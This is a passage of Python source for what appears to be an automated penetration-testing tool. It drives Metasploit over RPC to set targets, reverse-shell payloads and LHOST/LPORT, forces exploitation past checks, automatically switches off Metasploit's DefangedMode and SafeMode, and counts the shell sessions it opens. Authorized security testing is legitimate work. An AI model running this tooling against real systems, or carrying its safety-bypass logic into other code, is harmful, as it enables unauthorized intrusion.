                        continue

                if not payload_set_successfully:
                    self.logger.warning(
                        "No compatible payload found after trying dynamic fallbacks, "
                        "module may use built-in payload"
                    )
                    payload_supported = False

                # Check if LHOST/LPORT are actually supported by querying module options
                # This prevents "Unknown datastore option" errors
                # Only try to set LHOST/LPORT if the module actually supports them
                # Check via module options first
                if "LHOST" in module_options or self._module_needs_lhost(module_path, payload):
                    if not lhost:
                        lhost = self._get_local_ip(target)
                        self.logger.info(f"Auto-detected LHOST: {lhost}")
                    try:
                        exploit["LHOST"] = lhost
                        self.logger.info(f"Set LHOST to {lhost}")
                        lhost_lport_supported = True
                    except Exception as e:
                        self.logger.debug(f"Could not set LHOST: {e}")
                else:
                    self.logger.debug(f"Module {module_path} does not require LHOST")

                if "LPORT" in module_options or (lhost_lport_supported and "reverse" in payload.lower()):
                    try:
                        exploit["LPORT"] = lport
                        self.logger.info(f"Set LPORT to {lport}")
                    except Exception as e:
                        self.logger.debug(f"Could not set LPORT: {e}")

            # Set ForceExploit for modules that need it (bypass check results)
            # Only set if the module actually supports this option
            force_exploit = params.get("force_exploit", False)
            force_exploit_supported = self._module_supports_force_exploit(module_options)
            should_force = (force_exploit or self._module_needs_force_exploit(module_path)) and force_exploit_supported

            if should_force:
                try:
                    exploit["ForceExploit"] = True
                    self.logger.info("Set ForceExploit to true (bypass check)")
                except Exception as e:
                    self.logger.debug(f"Could not set ForceExploit: {e}")
            elif force_exploit or self._module_needs_force_exploit(module_path):
                self.logger.debug(
                    f"Module {module_path} does not support ForceExploit option, skipping"
                )

            # Apply safety bypass options dynamically
            # This handles DefangedMode, SafeMode, and other safety features
            safety_console_commands = []
            safety_options_applied = self._get_safety_bypass_options(module_options)
            if safety_options_applied:
                safety_console_commands = self._apply_safety_bypass(
                    exploit, module_options, safety_console_commands
                )
                self.logger.info(
                    f"Applied {len(safety_options_applied)} safety bypass options: "
                    f"{list(safety_options_applied.keys())}"
                )

            # Apply required server options dynamically
            # This handles SRVHOST, CALLBACK_HOST, etc. for callback-based exploits
            server_options_applied = self._get_required_server_options(module_options, target)
            for opt_name, opt_value in server_options_applied.items():
                try:
                    exploit[opt_name] = opt_value
                    self.logger.info(f"Set {opt_name} to {opt_value}")
                    # Also add to console commands for redundancy
                    safety_console_commands.append(f"set {opt_name} {opt_value}")
                except Exception as e:
                    self.logger.debug(f"Could not set {opt_name}: {e}")

            # Auto-detect SSL settings to avoid 'wrong version number' errors
            # Many services (VNC, plain HTTP, IRC, etc.) don't use SSL
            ssl_disabled = False
            if "SSL" in module_options and "SSL" not in params:
                if self._should_disable_ssl(int(port), module_path):
                    try:
                        exploit["SSL"] = False
                        ssl_disabled = True
                        self.logger.info(
                            f"Auto-disabled SSL for port {port} (non-SSL service)"
                        )
                        safety_console_commands.append("set SSL false")
                    except Exception as e:
                        self.logger.debug(f"Could not disable SSL: {e}")

            # Set additional options if provided and supported
            additional_options = ["TARGETURI", "HTTPMethod", "SSL", "VHOST", "Proxies"]
            for option in additional_options:
                if option in params and option in module_options:
                    try:
                        exploit[option] = params[option]
                    except Exception as e:
                        self.logger.warning(f"Could not set {option}: {e}")

            self.logger.info(f"Executing {module_type} module: {module_path} against {target}:{port}")

            # Record session count BEFORE exploit execution
            # This is critical to accurately count NEW sessions created by THIS exploit
            # BUG FIX: Add robust error handling for session list retrieval
            try:
                sessions_before = self.client.sessions.list
                if sessions_before is None:
                    self.logger.warning("sessions.list returned None before exploit - treating as empty")
                    session_ids_before = set()
                elif isinstance(sessions_before, dict):
                    session_ids_before = set(sessions_before.keys())
                    self.logger.info(f"BEFORE EXPLOIT: {len(session_ids_before)} existing session(s): {list(session_ids_before)}")
                else:
                    self.logger.error(f"Unexpected sessions type: {type(sessions_before)} - treating as empty")
                    session_ids_before = set()
            except Exception as e:
                self.logger.error(f"Failed to get sessions before exploit: {e} - treating as empty")
                session_ids_before = set()

            # Create console to capture output
            console = self.client.consoles.console()

            # Execute module with output capture via console
            exploit_command = f"use {module_path}\n"
            exploit_command += f"set RHOSTS {target}\n"
            exploit_command += f"set RPORT {port}\n"

            # Only include payload for exploit modules
            if module_type == "exploit" and payload != "None":
                exploit_command += f"set PAYLOAD {payload}\n"
                self.logger.info(f"Console command will set PAYLOAD to {payload}")

            # Only include LHOST/LPORT if supported (exploit modules with reverse payloads)
            if module_type == "exploit" and lhost_lport_supported and lhost:
                exploit_command += f"set LHOST {lhost}\n"
                exploit_command += f"set LPORT {lport}\n"
                self.logger.info(f"Console command will set LHOST={lhost}, LPORT={lport}")
            
            # Add ForceExploit if needed and supported (bypasses exploitability checks)
            # Only applicable to exploit modules
            if module_type == "exploit" and should_force:
                exploit_command += "set ForceExploit true\n"
                self.logger.info("Console command will set ForceExploit=true")

            # Add safety bypass commands (DefangedMode, SafeMode, etc.)
            for safety_cmd in safety_console_commands:
                exploit_command += f"{safety_cmd}\n"

            # Add additional options if provided
            for option in additional_options:
                if option in params and option in module_options:
                    exploit_command += f"set {option} {params[option]}\n"

            # Use correct execution command based on module type
            # - "exploit" for exploit modules (drops shells)
            # - "run" for auxiliary/post modules (scanners, admin tools)
            execution_cmd = "exploit" if module_type == "exploit" else "run"
            exploit_command += f"{execution_cmd}\n"
            self.logger.info(f"Using execution command: {execution_cmd}")

            # Execute command and capture output
            console.write(exploit_command)

            # Wait for execution and capture output
            # Poll console until exploit completes or timeout
            max_wait = 30  # seconds
            poll_interval = 2
            waited = 0
            exploit_output = ""

            while waited < max_wait:
                time.sleep(poll_interval)
                waited += poll_interval

                console_data = console.read()

                # pymetasploit3 console.read() returns dict with 'data', 'busy', 'prompt'
                if isinstance(console_data, dict):
                    data = console_data.get("data", "")
                    if data:
                        exploit_output += data
                    # Stop polling if console is no longer busy
                    if not console_data.get("busy", False):
                        break
                elif isinstance(console_data, str):
                    exploit_output += console_data
                elif console_data is not None:
                    exploit_output += str(console_data)

            # Ensure exploit_output is a string
            if not exploit_output:
                exploit_output = "[No console output captured]"

            self.logger.debug(
                f"Captured exploit output ({len(exploit_output)} chars): {exploit_output[:500]}"
            )

            # Check for NEW sessions created by THIS exploit
            # Compare sessions after exploit to sessions before
            # BUG FIX: Add robust error handling and detailed logging
            try:
                sessions_after = self.client.sessions.list
                if sessions_after is None:
                    self.logger.warning("sessions.list returned None after exploit - treating as empty")
                    session_ids_after = set()
                elif isinstance(sessions_after, dict):
                    session_ids_after = set(sessions_after.keys())
                    self.logger.info(f"AFTER EXPLOIT: {len(session_ids_after)} total session(s): {list(session_ids_after)}")
                else:
                    self.logger.error(f"Unexpected sessions type after exploit: {type(sessions_after)} - treating as empty")
                    session_ids_after = set()
            except Exception as e:
                self.logger.error(f"Failed to get sessions after exploit: {e} - treating as empty")
                session_ids_after = set()
            
            # Calculate NEW sessions (not existing ones)
            new_session_ids = session_ids_after - session_ids_before
            new_session_count = len(new_session_ids)
            total_session_count = len(session_ids_after)
            
            # CRITICAL LOGGING: Report actual new sessions vs total
            self.logger.info(
                f"SESSION ANALYSIS: Total={total_session_count}, "
                f"Before={len(session_ids_before)}, "
                f"New={new_session_count}"
            )
            
            if new_session_count > 0:
                self.logger.info(f"SUCCESS: Created {new_session_count} NEW SESSION(S): {list(new_session_ids)}")
            elif total_session_count > 0:
                self.logger.warning(
                    f"No new sessions created by this exploit. "
                    f"{total_session_count} existing session(s) from previous exploits remain open."
                )
            else:
                self.logger.info("No sessions exist (before or after exploit)")

            execution_time = time.time() - start_time

            # Analyze exploit output for specific failure patterns
            # Pass module_type to enable auxiliary-specific success detection
            # IMPORTANT: Use new_session_count (sessions created by THIS exploit), not total
            failure_analysis = self._analyze_exploit_output(
                exploit_output, new_session_count, module_type
            )

            # Determine success based on module type
            # - Exploit modules: success = NEW session established by THIS exploit
            # - Auxiliary/Post modules: success = ran without critical errors OR [+] patterns
            if module_type == "exploit":
                execution_success = new_session_count > 0
                output = f"Exploit executed. New sessions: {new_session_count} (total: {total_session_count})\n"
                if new_session_count > 0:
                    output += f"New session IDs: {list(new_session_ids)}\n"
            else:
                # Auxiliary modules don't create sessions - check for success/error patterns
                # [+] is the standard Metasploit success indicator for auxiliary modules
                has_error = any(
                    pattern in exploit_output.lower()
                    for pattern in ["error", "failed", "exception"]
                )
                # Only consider [-] as error if no [+] is present
                has_error_indicator = "[-]" in exploit_output and "[+]" not in exploit_output
                has_success = any(
                    pattern in exploit_output.lower()
                    for pattern in ["[+]", "success", "vulnerable", "found", "bypass"]
                )
                # Success if we have positive indicators OR no explicit errors
                execution_success = has_success or (not has_error and not has_error_indicator)
                output = f"Auxiliary module executed. Type: {module_type}\n"
                output += f"Sessions created by this module: {new_session_count}\n"
                if has_success:
                    output += "SUCCESS: Auxiliary action completed successfully\n"

            # Add detailed execution info for reporting
            output += f"\n=== METASPLOIT EXECUTION DETAILS ===\n"
            output += f"Module Type: {module_type}\n"
            output += f"Target: {target}:{port}\n"
            output += f"Module: {module_path}\n"
            if module_type == "exploit":
                output += f"Payload: {payload}\n"
                output += f"Payload Supported: {payload_supported}\n"
                output += f"LHOST/LPORT Supported: {lhost_lport_supported}\n"
            output += f"Parameters: {params}\n"
            output += f"Commands:\n"
            output += f'  msfconsole -x "use {module_path}"\n'
            output += f"  set RHOSTS {target}\n"
            output += f"  set RPORT {port}\n"
            if module_type == "exploit" and payload_supported:
                output += f"  set PAYLOAD {payload}\n"
            if module_type == "exploit" and lhost_lport_supported:
                # Reflect actual values used
                try:
                    val_lhost = exploit["LHOST"]
                    output += f"  set LHOST {val_lhost}\n"
                except Exception:
                    if "lhost" in params:
                        output += f"  set LHOST {params['lhost']}\n"

                try:
                    val_lport = exploit["LPORT"]
                    output += f"  set LPORT {val_lport}\n"
                except Exception:
                    if "lport" in params:
                        output += f"  set LPORT {params['lport']}\n"
            # Use correct execution command in output
            output += f"  {execution_cmd}\n"

            # Add captured module output
            output += f"\n=== MODULE OUTPUT ===\n"
            output += exploit_output
            output += f"\n=== ANALYSIS ===\n"
            output += failure_analysis

            commands = [f"use {module_path}", f"set RHOSTS {target}", f"set RPORT {port}"]

            if module_type == "exploit" and payload_supported:
                commands.append(f"set PAYLOAD {payload}")

            if module_type == "exploit" and lhost_lport_supported:
                # Reflect the actual LHOST/LPORT used (including auto-detected values)
                try:
                    val_lhost = exploit["LHOST"]
                    commands.append(f"set LHOST {val_lhost}")
                except Exception:
                    if "lhost" in params:
                        commands.append(f"set LHOST {params['lhost']}")

                try:
                    val_lport = exploit["LPORT"]
                    commands.append(f"set LPORT {val_lport}")
                except Exception:
                    if "lport" in params:
                        commands.append(f"set LPORT {params['lport']}")

            # Add additional options to commands
            for option in additional_options:
                if option in params and option in module_options:
                    commands.append(f"set {option} {params[option]}")

            # Add safety bypass commands to the commands list
            commands.extend(safety_console_commands)

            # Use correct execution command
            commands.append(execution_cmd)

            # Determine error message based on module type
            if module_type == "exploit":
                error_msg = None if execution_success else f"No session established. {failure_analysis}"
            else:
                error_msg = None if execution_success else f"Auxiliary module reported errors. {failure_analysis}"

            return ToolResult(
                success=execution_success,
                output=output,
                error=error_msg,
                metadata={
                    "execution_time": execution_time,
                    "tool_name": "metasploit_exploit",
                    "module_type": module_type,
                    "exploit_output": exploit_output,
                    "failure_analysis": failure_analysis,
                    "new_sessions_created": new_session_count,
                    "new_session_ids": list(new_session_ids),
                    "total_sessions": total_session_count,
                    "module": module_path,
                    "payload": payload if module_type == "exploit" else "N/A",
                    "target": target,
                    "port": port,
                    "payload_supported": payload_supported,
                    "lhost_lport_supported": lhost_lport_supported,
                    "safety_options_applied": safety_options_applied,
                    "server_options_applied": server_options_applied,
                    "module_options": list(module_options.keys()) if module_options else [],
                    "metasploit_commands": commands,
                    "parameters_sent": params,
                },
            )

        except Exception as e:
            self.logger.error(f"Metasploit exploit failed: {e}")
            return ToolResult(
                success=False,
                output="",
                error=str(e),
                metadata={
                    "execution_time": time.time() - start_time,
                    "tool_name": "metasploit_exploit",
                },
            )

    def validate_params(self, **kwargs) -> bool:
        """Validate required parameters"""
        params = kwargs
        required = ["module", "target", "port"]
        return all(param in params for param in required)

    def check_availability(self) -> ToolResult:
        """Check if Metasploit service is available and ready"""
        try:
            if not self._ensure_service_running():
                return ToolResult(
                    success=False,
                    output="",
                    error="Metasploit RPC service is not running and could not be started",
                    metadata={"service_running": False, "tool_name": "metasploit_exploit"},
                )

            self._connect()
            if self.client and hasattr(self.client, "modules"):
                return ToolResult(
                    success=True,
                    output="Metasploit RPC service is running and accessible",
                    error=None,
                    metadata={
                        "service_running": True,
                        "rpc_host": self.rpc_host,
                        "rpc_port": self.rpc_port,
                        "tool_name": "metasploit_exploit",
                    },
                )
            else:
                return ToolResult(
                    success=False,
                    output="",
                    error="Connected to RPC but client initialization failed",
                    metadata={
                        "service_running": True,
                        "client_initialized": False,
                        "tool_name": "metasploit_exploit",
                    },
                )

        except Exception as e:
            return ToolResult(
                success=False,
                output="",
                error=f"Metasploit availability check failed: {str(e)}",
                metadata={"service_running": False, "tool_name": "metasploit_exploit"},
            )

    def check_module(self, module_path: str) -> bool:
        """Check if module exists (for dry-run validation)"""
        try:
            self._connect()
            if self.client and hasattr(self.client, "modules"):
                module_type = self._detect_module_type(module_path)
                result = self.client.modules.use(module_type, module_path)
                # Check if module loaded correctly (returns False if invalid)
                return result is not False and result is not None
            else:
                self.logger.warning("Cannot check module - client not properly initialized")
                return False
        except Exception:
            return False

    def search_modules(self, query: str) -> list:
        """Search for Metasploit modules matching the query"""
        try:
            self._connect()
            if not self.client:
                return []

            modules = []

            # Try using pymetasploit3's modules.search method first
            try:
                if hasattr(self.client, "modules") and hasattr(self.client.modules, "search"):
                    res = self.client.modules.search(query)
                    if res:
                        for mod in res:
                            modules.append(
                                {
                                    "name": mod.get("fullname", ""),
                                    "description": mod.get("name", "No description"),
                                    "type": mod.get("type", "unknown"),
                                }
                            )
                        return modules
            except Exception as e:
                self.logger.debug(f"pymetasploit3 search failed: {e}")

            # Use RPC call for structured results if possible
            try:
                # The standard method is module.search
                res = self.client.call("module.search", [query])
                if isinstance(res, dict) and "modules" in res:
                    return res["modules"]
            except Exception as rpc_error:
                self.logger.debug(f"RPC search failed, falling back to console: {rpc_error}")

            # Fallback to console search
            console = self.client.consoles.console()
            console.write(f"search {query}\n")

            # Wait for output
            time.sleep(2)
            output = console.read()

            # Parse console output (simplified)
            if output and isinstance(output, str):
                for line in output.split("\n"):
                    line = line.strip()
                    if line.startswith("exploit/") or line.startswith("auxiliary/"):
                        parts = line.split()
                        if len(parts) > 0:
                            modules.append(
                                {
                                    "name": parts[0],
                                    "description": (
                                        " ".join(parts[1:]) if len(parts) > 1 else "No description"
                                    ),
                                    "type": parts[0].split("/")[0],
                                }
                            )

            return modules

        except Exception as e:
            self.logger.error(f"Search failed: {e}")
            return []
